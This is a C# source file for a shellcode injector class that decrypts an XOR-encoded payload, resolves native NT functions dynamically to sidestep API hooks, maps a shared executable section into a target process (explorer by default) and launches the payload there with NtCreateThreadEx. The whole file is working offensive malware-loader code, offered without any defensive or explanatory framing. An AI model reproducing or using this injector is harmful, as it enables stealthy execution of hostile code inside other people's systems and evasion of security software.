using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.ComponentModel;

namespace Injection
{
    class ProgramNtdll : IInjectionStrategy
    {

        private static readonly uint SECTION_MAP_READ = 0x0004;
        private static readonly uint SECTION_MAP_WRITE = 0x0002;
        private static readonly uint SECTION_MAP_EXECUTE = 0x0008;
        // https://docs.microsoft.com/en-us/windows/win32/memory/memory-protection-constants
        private static readonly uint PAGE_EXECUTE_READWRITE = 0x40;
        private static readonly uint SEC_COMMIT = 0x8000000;
        private static readonly uint PAGE_READWRITE = 0x04;
        private static readonly uint PAGE_READEXECUTE = 0x20;
        private static readonly uint PAGE_NOACCESS = 0x01;
        private static readonly uint MEM_RELEASE = 0x00008000;
        private static readonly uint MEM_DECOMMIT = 0x00004000;
        private static readonly uint DELETE = 0x00010000;

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public  delegate IntPtr NtCreateSectionDelegate(ref IntPtr SectionHandle, UInt32 DesiredAccess, IntPtr ObjectAttributes, ref UInt32 MaximumSize, UInt32 SectionPageProtection, UInt32 AllocationAttributes, IntPtr FileHandle);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate uint NtMapViewOfSectionDelegate(IntPtr SectionHandle, IntPtr ProcessHandle, ref IntPtr BaseAddress, IntPtr ZeroBits, IntPtr CommitSize, out ulong SectionOffset, out int ViewSize, uint InheritDisposition, uint AllocationType, uint Win32Protect);
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate uint NtUnmapViewOfSectionDelegate(IntPtr hProc, IntPtr baseAddr);
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate int NtCloseDelegate(IntPtr hObject);
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr CreateRemoteThreadDelegate(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate uint NtCreateThreadExDelegate(out IntPtr hThread, uint DesiredAccess, IntPtr ObjectAttributes, IntPtr ProcessHandle, IntPtr lpStartAddress, IntPtr lpParameter, [MarshalAs(UnmanagedType.Bool)] bool CreateSuspended, uint StackZeroBits, uint SizeOfStackCommit, uint SizeOfStackReserve, IntPtr lpBytesBuffer);
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool IsWow64ProcessDelegate([In] IntPtr hProcess, [Out] out bool lpSystemInfo);
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr OpenProcessDelegate(uint processAccess, bool bInheritHandle, int processId);
        
        private byte[] payload;
        public void Inject<T, U>(EncryptedPayload<T,U> encryptedPayload)
        {
            this.payload = CustomDecoder.DecryptRollingXORMultiSeed(encryptedPayload.shellcode, encryptedPayload.ivSeed);
        }
        private string processName = "explorer";

        public void SetProcessName(string processName)
        {
            this.processName = processName;
        }
        public void SetDownloadUrl(string downloadUrl)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadName(string payloadName)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadType(string payloadType)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }

        public void SetPayloadReflectionString(string payloadReflectionString)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void run()
        {
            if (this.payload == null || this.payload.Length == 0)
            {
                Console.WriteLine("Error: Buffer is empty.");
                return;
            }
            IntPtr hNtCreateSection = CoreDInvoke.GetNativeFunctionPointer("ntdll.dll", "NtCreateSection");
            NtCreateSectionDelegate NtCreateSection = (NtCreateSectionDelegate)Marshal.GetDelegateForFunctionPointer(hNtCreateSection, typeof(NtCreateSectionDelegate));
            IntPtr hNtMapViewOfSection = CoreDInvoke.GetNativeFunctionPointer("ntdll.dll", "NtMapViewOfSection");
            NtMapViewOfSectionDelegate NtMapViewOfSection = (NtMapViewOfSectionDelegate)Marshal.GetDelegateForFunctionPointer(hNtMapViewOfSection, typeof(NtMapViewOfSectionDelegate));
            IntPtr hNtUnmapViewOfSection = CoreDInvoke.GetNativeFunctionPointer("ntdll.dll", "NtUnmapViewOfSection");
            NtUnmapViewOfSectionDelegate NtUnmapViewOfSection = (NtUnmapViewOfSectionDelegate)Marshal.GetDelegateForFunctionPointer(hNtUnmapViewOfSection, typeof(NtUnmapViewOfSectionDelegate));
            IntPtr hOpenProcess = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "OpenProcess");
            OpenProcessDelegate OpenProcess = (OpenProcessDelegate)Marshal.GetDelegateForFunctionPointer(hOpenProcess, typeof(OpenProcessDelegate));
            IntPtr hNtClose = CoreDInvoke.GetNativeFunctionPointer("ntdll.dll", "NtClose");
            NtCloseDelegate NtClose = (NtCloseDelegate)Marshal.GetDelegateForFunctionPointer(hNtClose, typeof(NtCloseDelegate));
            IntPtr hCreateRemoteThread = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "CreateRemoteThread");
            CreateRemoteThreadDelegate CreateRemoteThread = (CreateRemoteThreadDelegate)Marshal.GetDelegateForFunctionPointer(hCreateRemoteThread, typeof(CreateRemoteThreadDelegate));
            IntPtr hNtCreateThreadEx = CoreDInvoke.GetNativeFunctionPointer("ntdll.dll", "NtCreateThreadEx");
            NtCreateThreadExDelegate NtCreateThreadEx = (NtCreateThreadExDelegate)Marshal.GetDelegateForFunctionPointer(hNtCreateThreadEx, typeof(NtCreateThreadExDelegate));
            IntPtr hIsWow64Process = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "IsWow64Process");
            IsWow64ProcessDelegate IsWow64Process = (IsWow64ProcessDelegate)Marshal.GetDelegateForFunctionPointer(hIsWow64Process, typeof(IsWow64ProcessDelegate));

            Process[] targetProcess = Process.GetProcessesByName(this.processName);
            if (targetProcess.Length == 0)
            {
                Console.WriteLine($"{this.processName} process not found.");
                return;
            }
            IntPtr hremoteProcess = OpenProcess(0x001F0FFF, false, targetProcess[0].Id);
            IntPtr hlocalProcess = Process.GetCurrentProcess().Handle;

            int len = this.payload.Length;
            uint bufferLength = (uint)len;
            IntPtr sectionHandler = new IntPtr(); 
            long createSection = (int)NtCreateSection(ref sectionHandler, SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE,IntPtr.Zero,ref bufferLength,PAGE_EXECUTE_READWRITE,SEC_COMMIT,IntPtr.Zero);

            IntPtr localBaseAddress = new IntPtr();
            int sizeLocal = 4096;
            ulong offsetSectionLocal = new ulong();

            long mapSectionLocal = NtMapViewOfSection(sectionHandler, hlocalProcess, ref localBaseAddress, IntPtr.Zero, IntPtr.Zero, out offsetSectionLocal, out sizeLocal, 2, 0, PAGE_READWRITE);

            var localBaseAddrString = string.Format("{0:X}", localBaseAddress); //Pointer -> String (DEC) format.
            UInt64 localBaseAddrInt = UInt64.Parse(localBaseAddrString); //String -> Integer
            string localBaseAddHex = localBaseAddrInt.ToString("x"); //Integer -> Hex

            IntPtr remoteBaseAddress = new IntPtr();
            int sizeRemote = 4096;
            ulong offsetSectionRemote = new ulong();
            long mapSectionRemote = NtMapViewOfSection(sectionHandler, hremoteProcess, ref remoteBaseAddress, IntPtr.Zero, IntPtr.Zero, out offsetSectionRemote, out sizeRemote, 2, 0, PAGE_READEXECUTE);

            var remoteBaseAddrString = string.Format("{0:X}", remoteBaseAddress); //Pointer -> String (DEC) format.
            UInt64 remoteBaseAddrInt = UInt64.Parse(remoteBaseAddrString); //String -> Integer
            string remoteBaseAddHex = remoteBaseAddrInt.ToString("x"); //Integer -> Hex

            Marshal.Copy(this.payload, 0, localBaseAddress, this.payload.Length);
            List<int> threadList = new List<int>();
            ProcessThreadCollection threadsBefore = Process.GetProcessById(targetProcess[0].Id).Threads;
            foreach (ProcessThread thread in threadsBefore)
            {
                threadList.Add(thread.Id);
            }

            IntPtr hRemoteThread;
            uint hThread = NtCreateThreadEx(out hRemoteThread, 0x1FFFFF, IntPtr.Zero, hremoteProcess, remoteBaseAddress, IntPtr.Zero, false, 0, 0, 0, IntPtr.Zero);

            if (hThread == 0x00)
            {
                Console.WriteLine("[+] Injection Succeded!");
            }
            else
            {
                Console.WriteLine("[-] Injection failed!");
            }

            uint unmapStatus = NtUnmapViewOfSection(hlocalProcess, localBaseAddress);
            int SectionStatus = NtClose(sectionHandler);
   
           }            
    }
}